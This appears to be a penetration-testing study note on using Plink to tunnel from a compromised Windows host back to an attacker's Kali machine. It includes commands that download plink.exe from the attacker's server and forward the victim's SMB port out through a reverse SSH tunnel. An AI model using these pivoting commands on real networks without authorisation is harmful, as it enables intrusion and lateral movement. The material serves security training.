# Plink

## When

You have a shell on a **Windows** host, `ssh.exe` is missing or too old, and you need a tunnel back to Kali. Plink is a single `.exe` you upload.

## How it works

Plink is the command-line PuTTY: an SSH client for Windows. Same forwarding flags as OpenSSH, with two differences that matter:

```text
-D  SOCKS on the PIVOT (where plink runs)   — not on Kali
-R  one port on Kali                        — no dynamic form
```

> **No remote dynamic forwarding.** Plink has no `-R <port>` without a destination, so it cannot open a SOCKS proxy on Kali. For that use `ssh.exe -R <port>` or [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Chisel|Chisel]] `R:socks`.

## Transfer

```shell
sudo cp /usr/share/windows-resources/binaries/plink.exe /var/www/html/
```

```powershell
powershell wget -Uri http://<kali-ip>/plink.exe -OutFile C:\Windows\Temp\plink.exe
```

## Remote forward — the usual use

**On Kali:**

```shell
sudo systemctl start ssh
```

**On the pivot:**

```powershell
C:\Windows\Temp\plink.exe -ssh -l <kali-user> -pwfile <passfile> -R 127.0.0.1:<kali-port>:127.0.0.1:<target-port> <kali-ip>
```

> `-R [listen-IP:]listen-port:host:port`. The `host:port` part is resolved **from the pivot**; the `listen-IP:listen-port` part is where it listens **on Kali**.

```powershell
C:\Windows\Temp\plink.exe -ssh -l <kali-user> -pw '<kali-pass>' -R 127.0.0.1:4455:127.0.0.1:445 <kali-ip>
```

> `-pw` still works on most builds but is **no longer in the 0.85 help output** — `-pwfile` is the documented form. If `-pw` is rejected, write the password to a file and use `-pwfile`.

**On Kali:**

```shell
ss -ntplu | grep 4455
smbclient -p 4455 -L //127.0.0.1/ -U '<user>%<pass>'
```

## Local dynamic — SOCKS on the pivot

```powershell
plink.exe -ssh -l <kali-user> -pw '<kali-pass>' -D 127.0.0.1:1080 <kali-ip>
```

> Opens a SOCKS proxy on the **pivot's** `127.0.0.1:1080`, exiting through Kali. Useful only when you can reach that port — for example through another forward. It is **not** the `R:socks` equivalent.

## Avoid the prompts

```powershell
cmd.exe /c echo y | plink.exe -ssh -l <user> -pw '<pass>' -R 127.0.0.1:4455:127.0.0.1:445 <kali-ip>
```

> Answers the host-key cache prompt. The cleaner way:

```powershell
plink.exe -ssh -batch -hostkey <fingerprint> -l <user> -pw '<pass>' -R 127.0.0.1:4455:127.0.0.1:445 <kali-ip>
```

> `-batch` disables **all** interactive prompts: if the host key is unknown, the connection is abandoned instead of hanging. `-hostkey` supplies the key so it does not need to be cached first.

## Useful flags

```text
-P <port>          SSH port on the server (default 22)
-l <user>          username
-pw '<pass>'       password (undocumented in 0.85, still works)
-pwfile <file>     password from a file (documented form)
-i <key>           private key file
-R [ip:]port:h:p   remote forward
-L [ip:]port:h:p   local forward
-D [ip:]port       dynamic SOCKS, on the pivot
-N                 no shell, tunnel only
-batch             no interactive prompts
-hostkey <fp>      pin the server host key
-v                 verbose
```

## Common mistakes

```text
Expecting R:socks            → Plink has no remote dynamic form
-D and looking on Kali       → -D listens on the pivot, not on Kali
No -batch, no echo y         → hangs on the host-key prompt
-pw rejected                 → use -pwfile
Wrong -P                     → the SSH port is -P, not -p
Forgetting -N                → a shell opens and the tunnel dies with it
```

## Next

| Finding | Go to |
| --- | --- |
| Port open on Kali | connect to `127.0.0.1:<kali-port>` |
| Need SOCKS on Kali | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/SSH\|ssh.exe]] `-R <port>` |
| `ssh.exe` available | prefer it — no upload |
| Need a full subnet | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Ligolo-ng\|Ligolo-ng]] |

## Related

- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Port Forwarding with Windows|Port Forwarding with Windows]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/SSH|SSH]] — the same client, built into Windows
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Netsh|Netsh]]
- [[OSCP/TTP/🔀 Lateral Movement/Playbook|Playbook]]

## References

- https://the.earth.li/~sgtatham/putty/latest/htmldoc/Chapter7.html
